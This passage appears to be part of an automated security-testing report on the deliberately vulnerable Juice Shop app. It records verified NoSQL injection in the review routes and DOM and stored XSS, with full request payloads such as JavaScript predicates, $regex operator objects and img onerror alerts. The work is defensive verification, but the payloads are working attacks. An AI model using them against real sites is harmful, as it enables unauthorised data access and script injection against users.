Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-041-cf7b35d1fea5c8fd-exchanges.json`, `evidence/T-041-cf7b35d1fea5c8fd-poc.har`, `evidence/T-041-cf7b35d1fea5c8fd-nosql-javascript-injection-in-where-predicates-http-1.png`, `evidence/T-041-cf7b35d1fea5c8fd-nosql-javascript-injection-in-where-predicates-http-2.png`

##### 🟥 Location routes/showProductReviews.ts:36 · variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-28 00:57 CET | [F-041](../assessment/appsec-assessment-juice-shop-standard.html#t-041) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 8, 13: 2 entries; true condition, steps 9, 11, 14, 16: 2 entries; false condition, steps 10, 12, 15, 17: 0 entries. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | anonymous | 200, 429 bytes |
| 4 | `GET /rest/products/1%27/reviews` | anonymous | 500, 2568 bytes |
| **8** | `GET /rest/products/1/reviews` | anonymous | 200, 429 bytes |
| **9** | `GET /rest/products/1%20%26%26%20%28134418%3D%3D%3D134418%29/reviews` | anonymous | 200, 429 bytes |
| **10** | `GET /rest/products/1%20%26%26%20%28134418%3D%3D%3D141224%29/reviews` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/1%20%26%26%20%28141224%21%3D%3D134418%29/reviews` | anonymous | 200, 429 bytes |
| **12** | `GET /rest/products/1%20%26%26%20%28141224%21%3D%3D141224%29/reviews` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/1/reviews` | anonymous | 200, 429 bytes |
| **14** | `GET /rest/products/1%20%26%26%20%28134418%3D%3D%3D134418%29/reviews` | anonymous | 200, 429 bytes |
| **15** | `GET /rest/products/1%20%26%26%20%28134418%3D%3D%3D141224%29/reviews` | anonymous | 200, 30 bytes |
| **16** | `GET /rest/products/1%20%26%26%20%28141224%21%3D%3D134418%29/reviews` | anonymous | 200, 429 bytes |
| **17** | `GET /rest/products/1%20%26%26%20%28141224%21%3D%3D141224%29/reviews` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-041-b045b630739bd45c-nosql-javascript-injection-in-where-predicates-http-1.png](evidence/T-041-b045b630739bd45c-nosql-javascript-injection-in-where-predicates-http-1.png)

![Evidence image evidence/T-041-b045b630739bd45c-nosql-javascript-injection-in-where-predicates-http-2.png](evidence/T-041-b045b630739bd45c-nosql-javascript-injection-in-where-predicates-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-041-b045b630739bd45c-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 13, 14, 15, 16, 17.

```text
Test agent's account: An unauthenticated attacker appends a JavaScript boolean predicate to the numeric product id in GET /rest/products/:id/reviews. The server concatenates it unescaped into a MongoDB $where expression, so a true predicate still returns the product's reviews while a false predicate suppresses them entirely, proving arbitrary JS predicate evaluation inside the database process.
```

**Normal request · step 8** · `GET /rest/products/1/reviews` as anonymous → 200, 429 bytes

```text
Test agent: Baseline request with plain numeric id returns the product's two reviews
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"6cG9R8jqsbqqnK4Br","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"hgPbi842q2S6cFL6T","liked":true}]}
```

**Attack · step 9** · `GET /rest/products/1%20%26%26%20%28134418%3D%3D%3D134418%29/reviews` as anonymous → 200, 429 bytes

```text
Test agent: True injected predicate appended to id still returns the same two reviews
⟦1 && (134418===134418)⟧: injected true JS predicate in id path parameter
```

```http
GET /rest/products/⟦1 && (134418===134418)⟧/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"6cG9R8jqsbqqnK4Br","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"hgPbi842q2S6cFL6T","liked":true}]}
```

**Outcome · step 10** · `GET /rest/products/1%20%26%26%20%28134418%3D%3D%3D141224%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: False injected predicate appended to id suppresses all reviews, proving the predicate is evaluated server-side
⟦1 && (134418===141224)⟧: injected false JS predicate in id path parameter
⟦"data":[]⟧: false predicate empties the review list, proving server-side JS evaluation
```

```http
GET /rest/products/⟦1 && (134418===141224)⟧/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success",⟦"data":[]⟧}
```

**Control · step 11** · `GET /rest/products/1%20%26%26%20%28141224%21%3D%3D134418%29/reviews` as anonymous → 200, 429 bytes

```text
Test agent: Second independent true predicate repeats the full-review result
```

```http
GET /rest/products/1 && (141224!==134418)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"6cG9R8jqsbqqnK4Br","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"hgPbi842q2S6cFL6T","liked":true}]}
```

**Control · step 12** · `GET /rest/products/1%20%26%26%20%28141224%21%3D%3D141224%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second independent false predicate again returns an empty result
```

```http
GET /rest/products/1 && (141224!==141224)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Normal request · step 13** (baseline input) · `GET /rest/products/1/reviews` as anonymous → 200, 429 bytes

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"6cG9R8jqsbqqnK4Br","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"hgPbi842q2S6cFL6T","liked":true}]}
```

**Attack · step 14** (true condition) · `GET /rest/products/1%20%26%26%20%28134418%3D%3D%3D134418%29/reviews` as anonymous → 200, 429 bytes

```text
Compared with the false condition in step 15: same status 200; /data has 0 entries there and 2 entries here, 2 of them not in the false condition's answer.
```

```http
GET /rest/products/1%20%26%26%20%28134418%3D%3D%3D134418%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"6cG9R8jqsbqqnK4Br","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"hgPbi842q2S6cFL6T","liked":true}]}
```

**Attack · step 15** (false condition) · `GET /rest/products/1%20%26%26%20%28134418%3D%3D%3D141224%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 8: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%20%26%26%20%28134418%3D%3D%3D141224%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 16** (true condition, second form) · `GET /rest/products/1%20%26%26%20%28141224%21%3D%3D134418%29/reviews` as anonymous → 200, 429 bytes

```text
Compared with the false condition, second form in step 17: same status 200; /data has 0 entries there and 2 entries here, 2 of them not in the false condition, second form's answer.
```

```http
GET /rest/products/1%20%26%26%20%28141224%21%3D%3D134418%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"6cG9R8jqsbqqnK4Br","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"hgPbi842q2S6cFL6T","liked":true}]}
```

**Attack · step 17** (false condition, second form) · `GET /rest/products/1%20%26%26%20%28141224%21%3D%3D141224%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 8: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%20%26%26%20%28141224%21%3D%3D141224%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/:id/reviews` as code.
- **Test** — Recorded 12 HTTP responses, including responses to true and false conditions. Request entries without a recorded response: 1.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/:id/reviews
Template   1 && {{predicate}}
Responses  baseline 200, 429 B; crafted 500 · 200, 429 B · 200, 30 B

the agent said: "The id path param is concatenated unquoted into a MongoDB $where JS predicate; if the noSqlCommandChallenge truncation path is active, injecting additional JS boolean predicates after the numeric id changes which reviews are returned, while false predicates suppress all reviews."
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-041-b045b630739bd45c-exchanges.json`, `evidence/T-041-b045b630739bd45c-poc.har`, `evidence/T-041-b045b630739bd45c-nosql-javascript-injection-in-where-predicates-http-1.png`, `evidence/T-041-b045b630739bd45c-nosql-javascript-injection-in-where-predicates-http-2.png`

<a id="t-096"></a>
#### 🟥 T-096 · NoSQL operator injection in review update — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟡 Medium → 🟠 High** | CWE-943 · injection | not-reviewed | 2026-12-27 23:46 CET | [F-096](../assessment/appsec-assessment-juice-shop-standard.html#t-096) |

**What the test showed:** NoSQL injection through id, because only a syntax break in id makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced '$regex', steps 10, 13: no engine error; syntax break '$regex', steps 9, 12: engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity Medium → High.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/products/1/reviews` | anonymous | 200, 429 bytes |
| **9** | `PATCH /rest/products/reviews` | account-1 | 500, 2669 bytes |
| **10** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| **11** | `GET /rest/products/1/reviews` | account-1 | 200, 429 bytes |
| **12** | `PATCH /rest/products/reviews` | account-1 | 500, 2669 bytes |
| **13** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| **14** | `GET /rest/products/1/reviews` | account-1 | 200, 429 bytes |
| 17 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 18 | `GET /rest/products/1/reviews` | account-1 | 200, 429 bytes |
| 19 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 20 | `GET /rest/products/1/reviews` | account-1 | 200, 429 bytes |
| 21 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 22 | `GET /rest/products/1/reviews` | account-1 | 200, 429 bytes |
| 23 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 24 | `GET /rest/products/1/reviews` | account-1 | 200, 429 bytes |
| … | 12 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-096-nosql-operator-injection-in-review-update-http-1.png](evidence/T-096-nosql-operator-injection-in-review-update-http-1.png)

![Evidence image evidence/T-096-nosql-operator-injection-in-review-update-http-3.png](evidence/T-096-nosql-operator-injection-in-review-update-http-3.png)

![Evidence image evidence/T-096-nosql-operator-injection-in-review-update-explanation-1.png](evidence/T-096-nosql-operator-injection-in-review-update-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-096-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 9, whose answer is withheld or not kept; the excerpt of step 10, whose answer is withheld or not kept; the excerpt of step 11, whose answer is withheld or not kept; the excerpt of step 12, whose answer is withheld or not kept; the excerpt of step 13, whose answer is withheld or not kept; the excerpt of step 14, whose answer is withheld or not kept.

```text
Test agent's account: Crafted $regex operator in id causes a 500 engine error when unbalanced vs 200 when balanced, proving id is parsed as a live operator, not a literal. No cited step shows an actual overwritten review; bodies are withheld and GETs (11,14) only confirm no engine error. Multi:true overwrite impact is inferred, not directly shown.
```

**Attack · step 9** · `PATCH /rest/products/reviews` as account-1 → 500, 2669 bytes

```text
Test agent: Unbalanced $regex operator sent as id
Verifier's observation: engine error
⟦{"$regex":"(vrfa639cdf026eb1e02"}⟧: Unbalanced regex syntax in id triggers backend engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfa639cdf0 operator-injection-test","id":⟦{"$regex":"(vrfa639cdf026eb1e02"}⟧}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 10** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Balanced $regex operator sent as id
Verifier's observation: no engine error
⟦{"$regex":"vrfa639cdf026eb1e02"}⟧: Balanced regex syntax in identical request succeeds
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfa639cdf0 operator-injection-test","id":⟦{"$regex":"vrfa639cdf026eb1e02"}⟧}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Outcome · step 11** · `GET /rest/products/1/reviews` as account-1 → 200, 429 bytes

```text
Test agent: Follow-up read after balanced control (no engine error; content not shown)
Verifier's observation: no engine error
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 12** · `PATCH /rest/products/reviews` as account-1 → 500, 2669 bytes

```text
Test agent: Repeat of unbalanced operator request
Verifier's observation: engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfa639cdf0 operator-injection-test","id":{"$regex":"(vrfa639cdf026eb1e02"}}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 13** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Repeat of balanced operator control
Verifier's observation: no engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfa639cdf0 operator-injection-test","id":{"$regex":"vrfa639cdf026eb1e02"}}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Outcome · step 14** · `GET /rest/products/1/reviews` as account-1 → 200, 429 bytes

```text
Test agent: Second follow-up read (no engine error; content not shown)
Verifier's observation: no engine error
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 27 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions. Request entries without a recorded response: 1.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   PATCH /rest/products/reviews
Responses  baseline 200, 41 B · 200, 429 B; crafted 500 · 200 · 200, 41 B · 200, 429 B

the agent said: "The id field accepts a MongoDB-style operator object instead of a literal string; an operator that matches many documents (e.g. $ne against an empty string) combined with multi:true overwrites the message of reviews not authored by account-1, unlike a literal non-matching id."

experiment check: the selected text is part of a sent value, so its presence may be an echo
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-943` · files: `evidence/T-096-exchanges.json`, `evidence/T-096-poc.har`, `evidence/T-096-nosql-operator-injection-in-review-update-http-1.png`, `evidence/T-096-nosql-operator-injection-in-review-update-http-3.png`, `evidence/T-096-nosql-operator-injection-in-review-update-explanation-1.png` · [test details](#details-t-096)

<a id="t-095"></a>
#### 🟦 T-095 · NoSQL operator injection in review like — routes/likeProductReviews.ts:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-943 · injection | needs-attention | 2026-12-27 23:43 CET | [F-095](../assessment/appsec-assessment-juice-shop-standard.html#t-095) |

Runtime test: no result. No proof: the test ran, but the controls stopped at step 19, where control 'true #1' was refused (HTTP 403).

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **4** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **5** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **6** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **7** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 11 | `POST /rest/products/reviews` | account-1 | 200, 476 bytes |
| 12 | `GET /rest/products/1/reviews` | account-1 | 200, 399 bytes |
| **13** | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |
| 17 | `POST /rest/products/reviews` | account-1 | 200, 316 bytes |
| 18 | `GET /rest/products/1/reviews` | account-1 | 200, 429 bytes |
| **19** | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-095-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Attack · step 19** (true condition) · `POST /rest/products/reviews` as account-1 → 403, 23 bytes

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"⟦marker⟧":"vrf5686caba","id":{"$in":["⟦6cG9R8jqsbqqnK4Br⟧"]}}

⟦HTTP/1.1 403 Forbidden⟧
content-type: application/json; charset=utf-8

⟦{"error":"Not allowed"}⟧
```

**Step 4** · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"⟦id⟧":{"$regex":"⟦(vrf5686caba8728411e⟧"}}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"Wrong Params"}
```

**Step 5** · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"⟦id⟧":{"$regex":"⟦vrf5686caba8728411e⟧"}}

HTTP/1.1 404 Not Found
content-type: application/json; charset=utf-8

{"error":"Not found"}
```

**Step 6** · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"⟦id⟧":{"$regex":"⟦(vrf5686caba8728411e⟧"}}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"Wrong Params"}
```

**Step 7** · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"⟦id⟧":{"$regex":"⟦vrf5686caba8728411e⟧"}}

HTTP/1.1 404 Not Found
content-type: application/json; charset=utf-8

{"error":"Not found"}
```

**Step 13** · `POST /rest/products/reviews` as account-1 → 403, 23 bytes

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"⟦marker⟧":"vrf5686caba","id":{"$in":["⟦hgPbi842q2S6cFL6T⟧"]}}

⟦HTTP/1.1 403 Forbidden⟧
content-type: application/json; charset=utf-8

⟦{"error":"Not allowed"}⟧
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 11 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — the controls stopped at step 19, where control 'true #1' was refused (HTTP 403).
- **Runtime test** — no result. No proof: the test ran, but the controls stopped at step 19, where control 'true #1' was refused (HTTP 403).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  baseline 200, 476 B · 200, 399 B · 200, 316 B · 200, 429 B; crafted 400 · 404 · 403, 23 B

the agent said: "Posting id as a NoSQL operator object ($in/$nin) instead of a string matches and likes review 6cG9R8jqsbqqnK4Br (currently unliked, likesCount 0) without naming it directly, proving operator injection in the _id selector."

experiment check: the controls stopped at step 19, where control 'true #1' was refused (HTTP 403)
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-095-poc.har`, `evidence/T-095-nosql-operator-injection-in-review-like-http-1.png` · [test details](#details-t-095)

### Cross-Site Scripting (XSS)

<a id="t-043"></a>
#### 🟥 T-043 · DOM XSS from search query parameter — search-result.component.ts:146

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | 🟠 High, unchanged | CWE-79 · XSS | not-reviewed | 2026-12-28 00:43 CET | [F-043](../assessment/appsec-assessment-juice-shop-standard.html#t-043) |

**What the test showed:** Cross-site scripting, because a script sent in the request ran in the browser.

- ✓ **Why this proves it:** The browser showed a dialog with the Verifier's random marker. Only a script that ran can produce it; a payload that is merely reflected in the answer does not count.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **1** | `browser GET /#/search?q=<img src=x onerror=alert('vrf6f39cb0d'.concat('4229a9a1'))>` | anonymous | 200, 9984 bytes, marker executed, 48 requests |

##### Exploit in the application

![Application screenshot evidence/T-043-dom-xss-from-search-query-parameter.png](evidence/T-043-dom-xss-from-search-query-parameter.png)

```text
Application browser capture; highlights and captions added by the Verifier. Illustrates recorded step 1. View as anonymous. Dialog drawn from the recorded execution event.
```

```text
Test agent's explanation: Screenshot shows the alert dialog with the marker value fired after loading the crafted search URL.
```


##### Evidence images

![Evidence image evidence/T-043-dom-xss-from-search-query-parameter-http-2.png](evidence/T-043-dom-xss-from-search-query-parameter-http-2.png)

![Evidence image evidence/T-043-dom-xss-from-search-query-parameter-explanation-1.png](evidence/T-043-dom-xss-from-search-query-parameter-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-043-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the second entry of step 1.

```text
Test agent's account: A victim who opens a crafted link (/#/search?q=<img src=x onerror=alert(marker)>) gets attacker JavaScript executed in their browser, because the search component renders q via innerHTML unsanitized.
```

**Attack · step 1** · `GET /#/search?q=<img src=x onerror=alert('vrf6f39cb0d'.concat('4229a9a1'))>` as anonymous → 200, 9984 bytes, marker executed, 48 requests

```text
Test agent: Browser loaded /#/search?q=<img onerror=alert(marker)> as anonymous
Verifier's observation: marker executed
⟦GET / HTTP/1.1⟧: Fragment payload never reaches server
```

```http
⟦GET / HTTP/1.1⟧

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8

HTTP/1.1 200 OK
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP request was recorded for this test.
- **Result** — The injected script ran in the browser.
- **Verdict** — 🔴 **Verified.**

Cross-run key `frontend/src/app/search-result/search-result.component.ts|CWE-79` · files: `evidence/T-043-dom-xss-from-search-query-parameter.json`, `evidence/T-043-dom-xss-from-search-query-parameter.png`, `evidence/T-043-poc.har`, `evidence/T-043-dom-xss-from-search-query-parameter-http-2.png`, `evidence/T-043-dom-xss-from-search-query-parameter-explanation-1.png` · [test details](#details-t-043)

<a id="t-107"></a>
#### 🟥 T-107 · Stored XSS — administration.component.ts:74

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | **🟡 Medium → 🟠 High** | CWE-79 · XSS | not-reviewed | 2026-12-28 00:50 CET | [F-107](../assessment/appsec-assessment-juice-shop-standard.html#t-107) |

**What the test showed:** Cross-site scripting, because a script sent in the request ran in the browser.

- ✓ **Why this proves it:** The browser showed a dialog with the Verifier's random marker. Only a script that ran can produce it; a payload that is merely reflected in the answer does not count.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity Medium → High.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /api/Users` | anonymous | 201, 374 bytes |
| **4** | `browser GET /#/administration` | admin-1 | 200, 9984 bytes, marker executed, 33 requests |

##### Exploit in the application

![Application screenshot evidence/T-107-stored-xss.png](evidence/T-107-stored-xss.png)

```text
Application browser capture; highlights and captions added by the Verifier. Illustrates recorded step 4. View as admin-1. Dialog drawn from the recorded execution event.
```

```text
Test agent's explanation: Screenshot shows admin administration page executing the injected alert from the stored malicious email.
```


##### Evidence images

![Evidence image evidence/T-107-stored-xss-http-1.png](evidence/T-107-stored-xss-http-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-107-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 4, which is not an exact quote from its recorded answer; mark 1, which is not in the URL-decoded request of step 3; mark 2, which is not in the answer shown of step 4.

```text
Test agent's account: An attacker registers an account whose email field contains an <img onerror> payload. The administration page trusts and renders this value via innerHTML, so when an admin opens the user list the payload executes in the admin's browser, as shown by the triggered alert dialog.
```

**Attack · step 3** · `POST /api/Users` as anonymous → 201, 374 bytes

```text
Test agent: Register a user with an HTML/script payload in the email field
```

```http
POST /api/Users HTTP/1.1

{"email":"vrf7872d086<img src=x onerror=\"alert('vrf7872d086'.concat('2ac16952'))\">@test.com","password":"Test1234!","passwordRepeat":"Test1234!"}

HTTP/1.1 201 Created
location: /api/Users/26
content-type: application/json; charset=utf-8

"email":"vrf7872d086<img src=x onerror=\"alert('vrf7872d086'.concat('2ac16952'))\">@test.com"
```

**Outcome · step 4** · `GET /#/administration` as admin-1 → 200, 9984 bytes, marker executed, 33 requests

```text
Test agent: Admin opens administration page; payload executes as a JS alert dialog
Verifier's observation: marker executed
```

```http
GET / HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — The injected script ran in the browser.
- **Verdict** — 🔴 **Verified.**

Cross-run key `frontend/src/app/administration/administration.component.ts|CWE-79` · files: `evidence/T-107-stored-xss.json`, `evidence/T-107-stored-xss.png`, `evidence/T-107-poc.har`, `evidence/T-107-stored-xss-http-1.png` · [test details](#details-t-107)

<a id="t-109"></a>
#### 🟦 T-109 · Reflected XSS — track-result.component.ts:49

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-79 · XSS | needs-attention | 2026-12-28 00:47 CET | [F-109](../assessment/appsec-assessment-juice-shop-standard.html#t-109) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
